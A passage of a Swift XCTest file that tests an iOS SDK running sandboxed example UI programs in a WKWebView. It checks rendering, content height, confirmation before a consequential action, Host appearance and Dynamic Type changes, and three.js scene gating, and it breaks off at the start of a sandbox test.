import CryptoKit
import XCTest
import SwiftUI
import WebKit
@testable import LittlePressAegis
import LittlePressContracts
@testable import LittlePressDemo

/// The packaged `aegis-quickjs-ui` runtime running its own example programs in a real WKWebView:
/// each must draw a first frame, report a content height and load any module it asks for.
@MainActor
final class AegisUiExampleHostTests: XCTestCase {
    private final class Seen {
        var statuses: [String] = []
        var reports: [String] = []
        var moduleFailures: [String] = []
        /// The runtime files the page or the Host read, by asset key.
        var runtimeReads: [String] = []
    }

    private func root(_ runtime: String = "2.0.0") throws -> URL {
        try XCTUnwrap(Bundle.main.resourceURL).appendingPathComponent(runtime, isDirectory: true)
    }

    private func controller(_ name: String, seen: Seen, runtime: String = "2.0.0", autoHeight: Bool = true,
                            maxContentHeight: CGFloat = AegisConfiguration.defaultMaxContentHeight,
                            appearance: AegisAppearance? = nil, sceneScripts: Bool = false,
                            source: String? = nil) throws -> AegisController {
        let root = try root(runtime)
        let example = root.appendingPathComponent("example", isDirectory: true)
        var artifactBytes = try Data(contentsOf: example.appendingPathComponent("\(name)-artifact.json"))
        // Another program in the example's place.
        if let program = source.map({ Data($0.utf8) }) {
            var delivery = try XCTUnwrap(JSONSerialization.jsonObject(with: artifactBytes) as? [String: Any])
            var entry = try XCTUnwrap(delivery["source"] as? [String: Any])
            entry["size_bytes"] = program.count
            entry["sha256"] = SHA256.hash(data: program).map { String(format: "%02x", $0) }.joined()
            delivery["source"] = entry
            artifactBytes = try JSONSerialization.data(withJSONObject: delivery)
        }
        let artifact = try AegisArtifactDecoder.decode(artifactBytes)
        XCTAssertEqual(artifact.runtime.id, AegisUiRuntimeDecoder.runtimeId)
        let state = try XCTUnwrap(JSONSerialization.jsonObject(
            with: Data(contentsOf: example.appendingPathComponent("\(name)-state.json"))) as? [String: Any])
        let manifest = try AegisUiRuntimeDecoder.manifest(Data(contentsOf: root.appendingPathComponent("manifest.json")))
        let allowed = Set(["manifest.json", "bootstrap.html", "bootstrap.js", "display.js", "worker.js"] + manifest.modules.map(\.assetKey))
        var revision = try XCTUnwrap(state["revision"] as? Int)
        var inputs = try XCTUnwrap(state["inputs"] as? [String: Any])
        let configuration = AegisConfiguration(
            artifactBytes: artifactBytes,
            policy: AegisHostPolicy(enabled: true, runtimes: [artifact.runtime],
                                    surfaceActions: Set(artifact.requiredActions), registeredActions: Set(artifact.requiredActions),
                                    clientEffects: [], fallbackText: "Unavailable"),
            readSource: { key, _ in try source.map { Data($0.utf8) } ?? Data(contentsOf: example.appendingPathComponent(key)) },
            readRuntime: { key in
                guard allowed.contains(key) else { throw CocoaError(.fileNoSuchFile) }
                seen.runtimeReads.append(key)
                return try Data(contentsOf: root.appendingPathComponent(key))
            },
            initialState: AegisSnapshot(revision: revision, inputs: inputs),
            actions: [:],
            setOutput: { name, value, expected, _ in
                guard expected == revision, artifact.outputs[name] != nil else { return .rejected("stale") }
                inputs[name] = value
                revision += 1
                return .committed(AegisSnapshot(revision: revision, inputs: inputs))
            },
            openURL: { _ in false },
            onReport: { name, _ in seen.reports.append(name) },
            onModuleFailure: { key, code in seen.moduleFailures.append("\(key):\(code)") },
            onStatus: { seen.statuses.append($0) },
            autoHeight: autoHeight,
            maxContentHeight: maxContentHeight,
            appearance: appearance,
            sceneScripts: sceneScripts)
        return AegisController(configuration: configuration)
    }

    private func evaluate(_ webView: WKWebView, _ script: String) async throws -> Any? {
        try await withCheckedThrowingContinuation { continuation in
            webView.__callAsyncJavaScript(script, arguments: [:], inFrame: nil, in: .page) { value, error in
                if let error { continuation.resume(throwing: error) } else { continuation.resume(returning: value) }
            }
        }
    }

    /// The demo's budget example end to end: its action changes an account, so the SDK asks first,
    /// outside the program, and the Host runs it only after Confirm. The surface keeps its height
    /// while the panel is open and after it closes.
    func testAConsequentialActionAsksFirstAndThenRuns() async throws {
        guard #available(iOS 18.0, *) else { throw XCTSkip("AegisController needs iOS 18") }
        let scene = try XCTUnwrap(UIApplication.shared.connectedScenes.first as? UIWindowScene)
        let previousKey = scene.windows.first(where: \.isKeyWindow)
        let host = try AegisUiExampleHost(example: "budget")
        let controller = try XCTUnwrap(host.controller)
        let window = UIWindow(windowScene: scene)
        window.rootViewController = UIHostingController(rootView: ScrollView { AegisSurface(controller: controller) })
        window.makeKeyAndVisible()
        defer {
            controller.dispose()
            window.isHidden = true
            previousKey?.makeKey()
        }
        func wait(_ seconds: TimeInterval, until done: () -> Bool) async throws {
            let deadline = Date().addingTimeInterval(seconds)
            while Date() < deadline, !done() {
                window.rootViewController?.view.layoutIfNeeded()
                try await Task.sleep(nanoseconds: 50_000_000)
            }
        }
        func pageText(_ webView: WKWebView) async throws -> String {
            try await evaluate(webView, "return document.body.innerText") as? String ?? ""
        }
        try await wait(25) { controller.phase == .ready && (controller.contentHeight ?? 0) > 400 }
        XCTAssertEqual(controller.phase, .ready)
        let webView = try XCTUnwrap(controller.webView)
        let height = try XCTUnwrap(controller.contentHeight)

        let clicked = try await evaluate(webView, """
            const button = [...document.querySelectorAll('button')].find(b => b.textContent.includes('Apply to account'));
            if (!button) return false;
            button.click();
            return true;
            """) as? Bool
        XCTAssertEqual(clicked, true)
        try await wait(8) { controller.confirmationPrompt != nil }
        let prompt = try XCTUnwrap(controller.confirmationPrompt)
        let before = try await pageText(webView)
        XCTAssertFalse(before.contains("Budget applied"), "the Host ran the action before the user confirmed")

        // Confirm ignores taps for half a second after the panel appears; wait that out.
        try await Task.sleep(nanoseconds: 1_200_000_000)
        prompt.confirm()
        try await wait(8) { controller.confirmationPrompt == nil }
        XCTAssertNil(controller.confirmationPrompt)
        var after = ""
        for _ in 0..<40 where !after.contains("Budget applied") {
            try await Task.sleep(nanoseconds: 100_000_000)
            after = try await pageText(webView)
        }
        XCTAssertTrue(after.contains("Budget applied"), after)
        XCTAssertEqual(controller.phase, .ready)
        XCTAssertEqual(controller.contentHeight ?? 0, height, accuracy: 40, "the surface jumped when the panel closed")
    }

    /// What the page says about how it is drawn: the look in use and a few computed styles.
    private func look(_ webView: WKWebView) async throws -> [String: String] {
        let value = try await evaluate(webView, """
            const root = getComputedStyle(document.documentElement), body = getComputedStyle(document.body);
            return { status: String(window.__lpStats?.appearance?.status ?? ''),
                     reason: String(window.__lpStats?.appearance?.reason ?? ''),
                     bg: root.getPropertyValue('--lp-bg').trim().toLowerCase(),
                     accent: root.getPropertyValue('--lp-accent').trim().toLowerCase(),
                     background: body.backgroundColor,
                     bodySize: body.fontSize,
                     minHeight: root.getPropertyValue('--lp-control-min-height').trim(),
                     inlineSize: document.documentElement.style.fontSize,
                     marker: String(window.__hostTestMarker ?? '') };
            """) as? [String: String]
        return try XCTUnwrap(value)
    }

    /// What is on screen: the colour of one pixel near the top left corner of the page, 0–255 each.
    private func drawnCorner(_ webView: WKWebView) async throws -> (image: UIImage, rgb: [Int]) {
        let image: UIImage = try await withCheckedThrowingContinuation { continuation in
            webView.takeSnapshot(with: nil) { image, error in
                if let image { continuation.resume(returning: image) }
                else { continuation.resume(throwing: error ?? CocoaError(.fileWriteUnknown)) }
            }
        }
        let cgImage = try XCTUnwrap(image.cgImage)
        var pixel = [UInt8](repeating: 0, count: 4)
        let context = try XCTUnwrap(CGContext(data: &pixel, width: 1, height: 1, bitsPerComponent: 8, bytesPerRow: 4,
                                              space: CGColorSpace(name: CGColorSpace.sRGB)!,
                                              bitmapInfo: CGImageAlphaInfo.premultipliedLast.rawValue))
        // Draw the image so that its pixel (6, 6) from the top left lands on the one pixel kept.
        context.draw(cgImage, in: CGRect(x: -6, y: CGFloat(6 + 1 - cgImage.height), width: CGFloat(cgImage.width),
                                         height: CGFloat(cgImage.height)))
        return (image, pixel.prefix(3).map(Int.init))
    }

    private func assertDrawn(_ rgb: [Int], _ expected: [Int], _ message: String, file: StaticString = #filePath, line: UInt = #line) {
        XCTAssertEqual(rgb.count, 3, message, file: file, line: line)
        for (got, want) in zip(rgb, expected) {
            XCTAssertEqual(got, want, accuracy: 3, "\(message): drew \(rgb), expected \(expected)", file: file, line: line)
        }
    }

    private static let night = AegisAppearance(
        colors: .init(bg: "#0B1F33", surface: "#13304D", border: "#2A4A6B", text: "#FFFFFF", muted: "#C7D3E0",
                      accent: "#7CC4FF", accentText: "#06121F", positive: "#6EE7A8", danger: "#FF9A9A",
                      warning: "#FFD27A", track: "#2A4A6B"),
        text: .init(body: 19, title: 24, heading: 21, caption: 15))
    private static let sand = AegisAppearance(
        colors: .init(bg: "#FFF8E7", surface: "#FFFFFF", border: "#E0D6BF", text: "#1A1A1A", muted: "#4A4A4A",
                      accent: "#7A3E00", accentText: "#FFFFFF", positive: "#116B3A", danger: "#A11A1A",
                      warning: "#7A4B00", track: "#E8DFC8"),
        text: .init(body: 23, title: 29, heading: 25, caption: 18), minTouchTarget: 52)

    /// What the built-in look draws for body text under the given Dynamic Type size.
    private func measureBuiltInBodySize(scene: UIWindowScene,
                                        dynamicType: DynamicTypeSize? = nil) async throws -> String {
        let previousKey = scene.windows.first(where: \.isKeyWindow)
        let seen = Seen()
        let controller = try controller("budget", seen: seen, appearance: nil)
        let window = UIWindow(windowScene: scene)
        let rootView: AnyView = if let dynamicType {
            AnyView(ScrollView { AegisSurface(controller: controller) }.environment(\.dynamicTypeSize, dynamicType))
        } else {
            AnyView(ScrollView { AegisSurface(controller: controller) })
        }
        window.rootViewController = UIHostingController(rootView: rootView)
        window.makeKeyAndVisible()
        defer {
            controller.dispose()
            window.isHidden = true
            previousKey?.makeKey()
        }
        let deadline = Date().addingTimeInterval(25)
        while Date() < deadline {
            window.rootViewController?.view.layoutIfNeeded()
            if controller.phase == .ready, let webView = controller.webView {
                let state = try await look(webView)
                if state["status"] == "built-in", !(state["inlineSize"] ?? "").isEmpty,
                   let size = state["bodySize"], !size.isEmpty {
                    return size
                }
            }
            try await Task.sleep(nanoseconds: 50_000_000)
        }
        XCTFail("built-in baseline did not become ready: status \(controller.status), statuses \(seen.statuses)")
        return ""
    }

    /// A page that showed a program at the phone's text size serves the next one at the Host's sizes.
    func testAReusedPageDoesNotKeepTheLastProgramsTextSize() async throws {
        guard #available(iOS 18.0, *) else { throw XCTSkip("AegisController needs iOS 18") }
        // No prepared spare: the only pooled page after the dispose is the first program's.
        AegisPrewarm.release()
        let scene = try XCTUnwrap(UIApplication.shared.connectedScenes.first as? UIWindowScene)
        _ = try await measureBuiltInBodySize(scene: scene)
        try await Task.sleep(nanoseconds: 1_500_000_000)
        let previousKey = scene.windows.first(where: \.isKeyWindow)
        let controller = try controller("budget", seen: Seen(), appearance: Self.night)
        let window = UIWindow(windowScene: scene)
        window.rootViewController = UIHostingController(rootView: ScrollView { AegisSurface(controller: controller) })
        window.makeKeyAndVisible()
        defer {
            controller.dispose()
            window.isHidden = true
            previousKey?.makeKey()
        }
        let deadline = Date().addingTimeInterval(25)
        while controller.phase != .ready, Date() < deadline { try await Task.sleep(nanoseconds: 50_000_000) }
        let state = try await look(try XCTUnwrap(controller.webView))
        XCTAssertEqual(state["bodySize"], "19px")
        XCTAssertEqual(state["inlineSize"], "")
    }

    /// The Host's look reaches a real page: the colours and text sizes it gave are the ones drawn,
    /// a later change repaints the same running program, and nil returns to the built-in look.
    func testTheHostAppearanceIsDrawnAndChangesWithoutARestart() async throws {
        guard #available(iOS 18.0, *) else { throw XCTSkip("AegisController needs iOS 18") }
        let scene = try XCTUnwrap(UIApplication.shared.connectedScenes.first as? UIWindowScene)
        let builtInBodySize = try await measureBuiltInBodySize(scene: scene)
        let previousKey = scene.windows.first(where: \.isKeyWindow)
        let seen = Seen()
        let controller = try controller("budget", seen: seen, appearance: Self.night)
        let window = UIWindow(windowScene: scene)
        window.rootViewController = UIHostingController(rootView: ScrollView { AegisSurface(controller: controller) })
        window.makeKeyAndVisible()
        defer {
            controller.dispose()
            window.isHidden = true
            previousKey?.makeKey()
        }
        func wait(_ seconds: TimeInterval, until done: () async throws -> Bool) async throws {
            let deadline = Date().addingTimeInterval(seconds)
            while Date() < deadline {
                window.rootViewController?.view.layoutIfNeeded()
                if try await done() { return }
                try await Task.sleep(nanoseconds: 50_000_000)
            }
        }
        try await wait(25) { controller.phase == .ready && controller.contentHeight != nil }
        XCTAssertEqual(controller.phase, .ready, "status \(controller.status), statuses \(seen.statuses)")
        let webView = try XCTUnwrap(controller.webView)

        let first = try await look(webView)
        XCTAssertEqual(first["status"], "host", first["reason"] ?? "")
        XCTAssertEqual(first["bg"], "#0b1f33")
        XCTAssertEqual(first["background"], "rgb(11, 31, 51)")
        XCTAssertEqual(first["bodySize"], "19px")
        XCTAssertEqual(first["minHeight"], "44px")
        // The Host sized the text, so the SDK adds no Dynamic Type scaling of its own.
        XCTAssertEqual(first["inlineSize"], "")
        // Not only the stylesheet: the pixels on screen are the Host's background.
        var launched: (image: UIImage, rgb: [Int])?
        try await wait(8) { launched = try await self.drawnCorner(webView); return launched?.rgb == [11, 31, 51] }
        assertDrawn(launched?.rgb ?? [], [11, 31, 51], "launch appearance")
        // Review evidence only: `TEST_RUNNER_AEGIS_UI_SHOTS=<directory>` saves both looks.
        let shots = ProcessInfo.processInfo.environment["AEGIS_UI_SHOTS"].map { URL(fileURLWithPath: $0) }
        if let shots, let image = launched?.image {
            try image.pngData()?.write(to: shots.appendingPathComponent("appearance-night.png"))
        }

        // A mark on the page and the state the program shows: both must survive the change.
        _ = try await evaluate(webView, "window.__hostTestMarker = 'kept'; return true")
        let statusesBefore = seen.statuses
        let textBefore = try await evaluate(webView, "return document.body.innerText") as? String

        controller.updateAppearance(Self.sand)
        var second: [String: String] = [:]
        try await wait(8) { second = try await self.look(webView); return second["bg"] == "#fff8e7" }
        XCTAssertEqual(second["status"], "host", second["reason"] ?? "")
        XCTAssertEqual(second["bg"], "#fff8e7")
        XCTAssertEqual(second["accent"], "#7a3e00")
        XCTAssertEqual(second["background"], "rgb(255, 248, 231)")
        XCTAssertEqual(second["bodySize"], "23px")
        XCTAssertEqual(second["minHeight"], "52px")
        XCTAssertEqual(second["marker"], "kept", "the page was loaded again")
        XCTAssertTrue(controller.webView === webView)
        XCTAssertEqual(controller.phase, .ready)
        XCTAssertEqual(seen.statuses, statusesBefore, "the program was started again")
        let textAfter = try await evaluate(webView, "return document.body.innerText") as? String
        XCTAssertEqual(textAfter, textBefore)
        // The page is painted again with the new look, and the native view follows its new height.
        var repainted: (image: UIImage, rgb: [Int])?
        var height = controller.contentHeight ?? 0
        var steadySince = Date()
        try await wait(10) {
            let next = controller.contentHeight ?? 0
            if next != height { height = next; steadySince = Date() }
            repainted = try await self.drawnCorner(webView)
            return repainted?.rgb == [255, 248, 231] && Date().timeIntervalSince(steadySince) >= 1
        }
        assertDrawn(repainted?.rgb ?? [], [255, 248, 231], "updated appearance")
        XCTAssertEqual(webView.bounds.height, height, accuracy: 1)
        if let shots, let image = repainted?.image {
            try image.pngData()?.write(to: shots.appendingPathComponent("appearance-sand.png"))
        }

        controller.updateAppearance(nil)
        var third: [String: String] = [:]
        try await wait(8) {
            third = try await self.look(webView)
            return third["status"] == "built-in" && !(third["inlineSize"] ?? "").isEmpty
        }
        XCTAssertEqual(third["status"], "built-in")
        XCTAssertNotEqual(third["bg"], "#fff8e7")
        XCTAssertEqual(third["bodySize"], builtInBodySize,
                       "removing host appearance must restore the built-in Dynamic Type size")
        XCTAssertEqual(third["marker"], "kept")
        XCTAssertEqual(controller.phase, .ready)
    }

    /// When a Host appearance fails the runtime's contrast check and falls back to the built-in
    /// look, Dynamic Type scaling stays active so accessibility text sizes do not shrink to 15 px.
    func testLowContrastFallbackKeepsDynamicTypeScaling() async throws {
        guard #available(iOS 18.0, *) else { throw XCTSkip("AegisController needs iOS 18") }
        let scene = try XCTUnwrap(UIApplication.shared.connectedScenes.first as? UIWindowScene)
        let previousKey = scene.windows.first(where: \.isKeyWindow)
        let seen = Seen()
        let controller = try controller("budget", seen: seen, appearance: nil)
        let window = UIWindow(windowScene: scene)
        window.rootViewController = UIHostingController(rootView:
            ScrollView { AegisSurface(controller: controller) }
                .environment(\.dynamicTypeSize, .accessibility5))
        window.makeKeyAndVisible()
        defer {
            controller.dispose()
            window.isHidden = true
            previousKey?.makeKey()
        }
        func wait(_ seconds: TimeInterval, until done: () async throws -> Bool) async throws {
            let deadline = Date().addingTimeInterval(seconds)
            while Date() < deadline {
                window.rootViewController?.view.layoutIfNeeded()
                if try await done() { return }
                try await Task.sleep(nanoseconds: 50_000_000)
            }
        }
        try await wait(25) { controller.phase == .ready && controller.contentHeight != nil }
        let webView = try XCTUnwrap(controller.webView)
        var builtIn: [String: String] = [:]
        try await wait(8) {
            builtIn = try await self.look(webView)
            return builtIn["status"] == "built-in" && !(builtIn["inlineSize"] ?? "").isEmpty
        }
        let builtInBody = try XCTUnwrap(builtIn["bodySize"])
        let builtInPx = Double(builtInBody.replacingOccurrences(of: "px", with: "")) ?? 0
        XCTAssertGreaterThan(builtInPx, 28, "accessibility5 built-in text should be scaled up, got \(builtInBody)")

        var lowContrast = Self.sand
        lowContrast.colors.text = lowContrast.colors.bg
        lowContrast.text.body = 46
        controller.updateAppearance(lowContrast)
        var fallback: [String: String] = [:]
        try await wait(8) {
            fallback = try await self.look(webView)
            return fallback["status"] == "fallback"
        }
        XCTAssertTrue(fallback["reason"]?.hasPrefix("contrast:") == true, fallback["reason"] ?? "")
        XCTAssertFalse((fallback["inlineSize"] ?? "").isEmpty)
        XCTAssertEqual(fallback["bodySize"], builtInBody,
                       "contrast fallback must keep the built-in accessibility Dynamic Type size")
        XCTAssertEqual(controller.phase, .ready)
    }

    /// Calling `updateAppearance(nil)` after switching light/dark mode re-sends the environment so
    /// the built-in look updates in place without restarting.
    func testBuiltInThemeUpdatesInPlaceOnUpdateAppearanceNil() async throws {
        guard #available(iOS 18.0, *) else { throw XCTSkip("AegisController needs iOS 18") }
        let scene = try XCTUnwrap(UIApplication.shared.connectedScenes.first as? UIWindowScene)
        let previousKey = scene.windows.first(where: \.isKeyWindow)
        let seen = Seen()
        let controller = try controller("budget", seen: seen, appearance: nil)
        let window = UIWindow(windowScene: scene)
        window.overrideUserInterfaceStyle = .light
        window.rootViewController = UIHostingController(rootView: ScrollView { AegisSurface(controller: controller) })
        window.makeKeyAndVisible()
        defer {
            controller.dispose()
            window.isHidden = true
            previousKey?.makeKey()
        }
        func wait(_ seconds: TimeInterval, until done: () async throws -> Bool) async throws {
            let deadline = Date().addingTimeInterval(seconds)
            while Date() < deadline {
                window.rootViewController?.view.layoutIfNeeded()
                if try await done() { return }
                try await Task.sleep(nanoseconds: 50_000_000)
            }
        }
        try await wait(25) { controller.phase == .ready && controller.contentHeight != nil }
        let webView = try XCTUnwrap(controller.webView)
        let light = try await look(webView)
        XCTAssertEqual(light["status"], "built-in")
        XCTAssertEqual(light["bg"], "#ffffff")
        _ = try await evaluate(webView, "window.__hostTestMarker = 'kept'; return true")

        window.overrideUserInterfaceStyle = .dark
        try await wait(5) { webView.traitCollection.userInterfaceStyle == .dark }
        XCTAssertEqual(webView.traitCollection.userInterfaceStyle, .dark)
        controller.updateAppearance(nil)

        var dark: [String: String] = [:]
        try await wait(8) {
            dark = try await self.look(webView)
            return dark["bg"] == "#111821"
        }
        XCTAssertEqual(dark["status"], "built-in")
        XCTAssertEqual(dark["bg"], "#111821")
        XCTAssertEqual(dark["marker"], "kept", "switching built-in light/dark should not reload")
        XCTAssertEqual(controller.phase, .ready)
    }

    func testEveryPackagedExampleDrawsAndReportsItsHeight() async throws {
        guard #available(iOS 18.0, *) else { throw XCTSkip("AegisController needs iOS 18") }
        let scene = try XCTUnwrap(UIApplication.shared.connectedScenes.first as? UIWindowScene)
        let previousKey = scene.windows.first(where: \.isKeyWindow)
        // The cinematic 3D examples run on 2.2.0, the others on the frozen 2.0.0.
        let examples = ["surface", "bounce", "budget", "projectile", "orbits"].map { ($0, "2.0.0") }
            + ["world-obeys", "galaxy-forge", "shape-shifter", "sunset-flock", "data-city", "glass-nave", "seed-hill"].map { ($0, "2.2.0") }
        for (name, runtime) in examples {
            let seen = Seen()
            let controller = try controller(name, seen: seen, runtime: runtime)
            let window = UIWindow(windowScene: scene)
            window.rootViewController = UIHostingController(rootView: ScrollView { AegisSurface(controller: controller) })
            window.makeKeyAndVisible()
            defer {
                controller.dispose()
                window.isHidden = true
                previousKey?.makeKey()
            }
            let started = Date()
            let deadline = started.addingTimeInterval(25)
            while Date() < deadline {
                window.rootViewController?.view.layoutIfNeeded()
                if controller.phase == .ready, controller.contentHeight != nil { break }
                if case .failed = controller.phase { break }
                try await Task.sleep(nanoseconds: 50_000_000)
            }
            let elapsed = Date().timeIntervalSince(started)
            XCTAssertEqual(controller.phase, .ready, "\(name): status \(controller.status), statuses \(seen.statuses)")
            // The page reports again as its content lays out and as a module (the 3D scene) arrives:
            // wait until the height has stayed the same for a second.
            var height = controller.contentHeight ?? 0
            var steadySince = Date()
            let settle = Date().addingTimeInterval(8)
            while Date() < settle, Date().timeIntervalSince(steadySince) < 1 {
                window.rootViewController?.view.layoutIfNeeded()
                try await Task.sleep(nanoseconds: 50_000_000)
                let next = controller.contentHeight ?? 0
                if next != height { height = next; steadySince = Date() }
            }
            XCTAssertGreaterThan(height, 40, name)
            XCTAssertLessThanOrEqual(height, AegisConfiguration.defaultMaxContentHeight, name)
            XCTAssertEqual(seen.moduleFailures, [], name)
            let webView = try XCTUnwrap(controller.webView)
            // The native view follows the reported height.
            XCTAssertEqual(webView.bounds.height, height, accuracy: 1, name)
            let drawn = try await evaluate(webView, """
                const canvases = [...document.querySelectorAll('canvas')];
                return { buttons: document.querySelectorAll('button').length,
                         inputs: document.querySelectorAll('input,select,textarea').length,
                         canvases: canvases.length,
                         text: (document.body.innerText || '').trim().length,
                         root: Math.ceil(document.body.firstElementChild?.getBoundingClientRect().height ?? 0),
                         webgl: canvases.some(c => { try { return !!(c.getContext('webgl2') || c.getContext('webgl')); } catch (_) { return false; } }) ? 1 : 0 };
                """) as? [String: NSNumber]
            let facts = try XCTUnwrap(drawn, name)
            XCTAssertGreaterThan(facts["text"]?.intValue ?? 0, 0, "\(name) drew no text")
            // Review evidence only: `TEST_RUNNER_AEGIS_UI_SHOTS=<directory>` saves what each example drew.
            if let directory = ProcessInfo.processInfo.environment["AEGIS_UI_SHOTS"] {
                let image: UIImage = try await withCheckedThrowingContinuation { continuation in
                    webView.takeSnapshot(with: nil) { image, error in
                        if let image { continuation.resume(returning: image) }
                        else { continuation.resume(throwing: error ?? CocoaError(.fileWriteUnknown)) }
                    }
                }
                try image.pngData()?.write(to: URL(fileURLWithPath: directory).appendingPathComponent("\(name).png"))
            }
            print("AEGIS_UI_EXAMPLE \(name) ready_ms=\(Int(elapsed * 1000)) height=\(Int(height)) " +
                  "buttons=\(facts["buttons"] ?? -1) inputs=\(facts["inputs"] ?? -1) canvases=\(facts["canvases"] ?? -1) " +
                  "text_chars=\(facts["text"] ?? -1) page_root_height=\(facts["root"] ?? -1) webgl_canvas=\(facts["webgl"] ?? -1) " +
                  "view_height=\(Int(webView.bounds.height)) statuses=\(seen.statuses) reports=\(seen.reports)")
        }
    }

    /// A board whose scene is drawn with three.js, in a real WKWebView: with `sceneScripts` the scene
    /// draws in its own Worker and follows the program; without it the Host's page never reads
    /// three.js, the scene is a note and the rest of the board works.
    func testAThreeJsBoardDrawsOnlyWhenTheHostAllowsIt() async throws {
        guard #available(iOS 18.0, *) else { throw XCTSkip("AegisController needs iOS 18") }
        let scene = try XCTUnwrap(UIApplication.shared.connectedScenes.first as? UIWindowScene)
        let previousKey = scene.windows.first(where: \.isKeyWindow)
        for allowed in [true, false] {
            // Verified modules are kept for the process; without them the reads below are this program's.
            VerifiedAegisAssetsCache.shared.removeAll()
            let seen = Seen()
            let controller = try controller("pump-station", seen: seen, runtime: "2.3.0", sceneScripts: allowed)
            let window = UIWindow(windowScene: scene)
            window.rootViewController = UIHostingController(rootView: ScrollView { AegisSurface(controller: controller) })
            window.makeKeyAndVisible()
            defer {
                controller.dispose()
                window.isHidden = true
                previousKey?.makeKey()
            }
            func wait(_ seconds: TimeInterval, until done: () async throws -> Bool) async throws -> Bool {
                let deadline = Date().addingTimeInterval(seconds)
                while Date() < deadline {
                    window.rootViewController?.view.layoutIfNeeded()
                    if try await done() { return true }
                    try await Task.sleep(nanoseconds: 100_000_000)
                }
                return false
            }
            let started = try await wait(25) { controller.phase == .ready && controller.contentHeight != nil }
            XCTAssertTrue(started, "status \(controller.status), statuses \(seen.statuses)")
            let webView = try XCTUnwrap(controller.webView)
            func facts() async throws -> [String: Any] {
                try await evaluate(webView, """
                    const stages = globalThis.__lpStages, canvas = document.querySelector('lp-three-scene > .lp-stage-canvas');
                    const report = canvas ? (await stages.report())[0] : null;
                    return { settled: stages?.settled === true, canvas: !!canvas, note: !!document.querySelector('lp-three-scene > .lp-scene-note'),
                             log: (stages?.log ?? []).map(entry => entry.code + ' ' + (entry.message ?? '')),
                             meshes: report?.meshes ?? 0, text: document.body.innerText };
                    """) as? [String: Any] ?? [:]
            }
            var last: [String: Any] = [:]
            // A Simulator draws WebGL in software: the first frame may take a while.
            let drew = try await wait(40) {
                last = try await facts()
                return last["settled"] as? Bool == true && (!allowed || (last["meshes"] as? Int ?? 0) > 0)
            }
            XCTAssertTrue(drew, "allowed \(allowed): \(last)")
            XCTAssertEqual(last["canvas"] as? Bool, allowed, "\(last)")
            XCTAssertEqual(last["note"] as? Bool, !allowed, "\(last)")
            XCTAssertEqual(last["log"] as? [String], allowed ? [] : ["not_allowed "])
            XCTAssertEqual(seen.runtimeReads.contains("three-stage.js"), allowed)
            XCTAssertEqual(seen.moduleFailures, [])

            let tripped = try await evaluate(webView, """
                const button = [...document.querySelectorAll('button')].find(b => b.textContent.includes('Trip P-101'));
                button?.click(); return !!button;
                """) as? Bool
            XCTAssertEqual(tripped, true)
            let tookOver = try await wait(20) {
                last = try await facts()
                return (last["text"] as? String ?? "").contains("P-103 took over")
            }
            XCTAssertTrue(tookOver, "allowed \(allowed): \(last)")
            XCTAssertEqual(last["log"] as? [String], allowed ? [] : ["not_allowed "])
            XCTAssertEqual(controller.phase, .ready)
            // Review evidence only: `TEST_RUNNER_AEGIS_UI_SHOTS=<directory>` saves what was drawn.
            if let directory = ProcessInfo.processInfo.environment["AEGIS_UI_SHOTS"] {
                let image = try await drawnCorner(webView).image
                try image.pngData()?.write(to: URL(fileURLWithPath: directory).appendingPathComponent("pump-station-\(allowed ? "on" : "off").png"))
            }
        }
    }

    /// Low `maxContentHeight` (< 220 pt) caps the real WKWebView directly, and `autoHeight: false`
    /// ignores `content_size` notices and obeys a low Host frame height (e.g. 100 pt) without
    /// enforcing the 220 pt minimum.
    func testLowMaxContentHeightAndAutoHeightOffInWebView() async throws {
        guard #available(iOS 18.0, *) else { throw XCTSkip("AegisController needs iOS 18") }
        let scene = try XCTUnwrap(UIApplication.shared.connectedScenes.first as? UIWindowScene)
        let previousKey = scene.windows.first(where: \.isKeyWindow)
        let shots = ProcessInfo.processInfo.environment["AEGIS_UI_SHOTS"].map { URL(fileURLWithPath: $0) }

        do {
            let seen = Seen()
            let controller = try controller("budget", seen: seen, maxContentHeight: 100)
            let window = UIWindow(windowScene: scene)
            window.rootViewController = UIHostingController(rootView: ScrollView { AegisSurface(controller: controller) })
            window.makeKeyAndVisible()
            defer {
                controller.dispose()
                window.isHidden = true
                previousKey?.makeKey()
            }
            let deadline = Date().addingTimeInterval(25)
            while Date() < deadline {
                window.rootViewController?.view.layoutIfNeeded()
                if controller.phase == .ready, controller.contentHeight == 100,
                   let view = controller.webView, abs(view.bounds.height - 100) <= 1 { break }
                try await Task.sleep(nanoseconds: 50_000_000)
            }
            XCTAssertEqual(controller.phase, .ready)
            XCTAssertEqual(controller.contentHeight, 100)
            let webView = try XCTUnwrap(controller.webView)
            XCTAssertEqual(webView.bounds.height, 100, accuracy: 1)
            if let shots, let rootView = window.rootViewController?.view {
                let renderer = UIGraphicsImageRenderer(bounds: rootView.bounds)
                let image = renderer.image { _ in rootView.drawHierarchy(in: rootView.bounds, afterScreenUpdates: true) }
                try image.pngData()?.write(to: shots.appendingPathComponent("low-max-height-100.png"))
            }
        }

        do {
            let seen = Seen()
            let controller = try controller("budget", seen: seen, autoHeight: false)
            let window = UIWindow(windowScene: scene)
            window.rootViewController = UIHostingController(rootView: ScrollView {
                AegisSurface(controller: controller).frame(height: 100)
            })
            window.makeKeyAndVisible()
            defer {
                controller.dispose()
                window.isHidden = true
                previousKey?.makeKey()
            }
            let deadline = Date().addingTimeInterval(25)
            while Date() < deadline {
                window.rootViewController?.view.layoutIfNeeded()
                if controller.phase == .ready { break }
                try await Task.sleep(nanoseconds: 50_000_000)
            }
            // Wait briefly for any content_size notices to arrive and confirm they are ignored.
            try await Task.sleep(nanoseconds: 500_000_000)
            window.rootViewController?.view.layoutIfNeeded()
            XCTAssertEqual(controller.phase, .ready)
            XCTAssertNil(controller.contentHeight)
            let webView = try XCTUnwrap(controller.webView)
            XCTAssertEqual(webView.bounds.height, 100, accuracy: 1)
            if let shots, let rootView = window.rootViewController?.view {
                let renderer = UIGraphicsImageRenderer(bounds: rootView.bounds)
                let image = renderer.image { _ in rootView.drawHierarchy(in: rootView.bounds, afterScreenUpdates: true) }
                try image.pngData()?.write(to: shots.appendingPathComponent("auto-height-off-100.png"))
            }
        }
    }

    /// The page has an origin of its own here, not the opaque one of the Web's sandboxed frame.
    func testASceneReachesNoNetworkStorageOrNewCode() async throws {
        guard #available(iOS 18.0, *) else { throw XCTSkip("AegisController needs iOS 18") }
        let scene = try XCTUnwrap(UIApplication.shared.connectedScenes.first as? UIWindowScene)
        let previousKey = scene.windows.first(where: \.isKeyWindow)
        let seen = Seen()
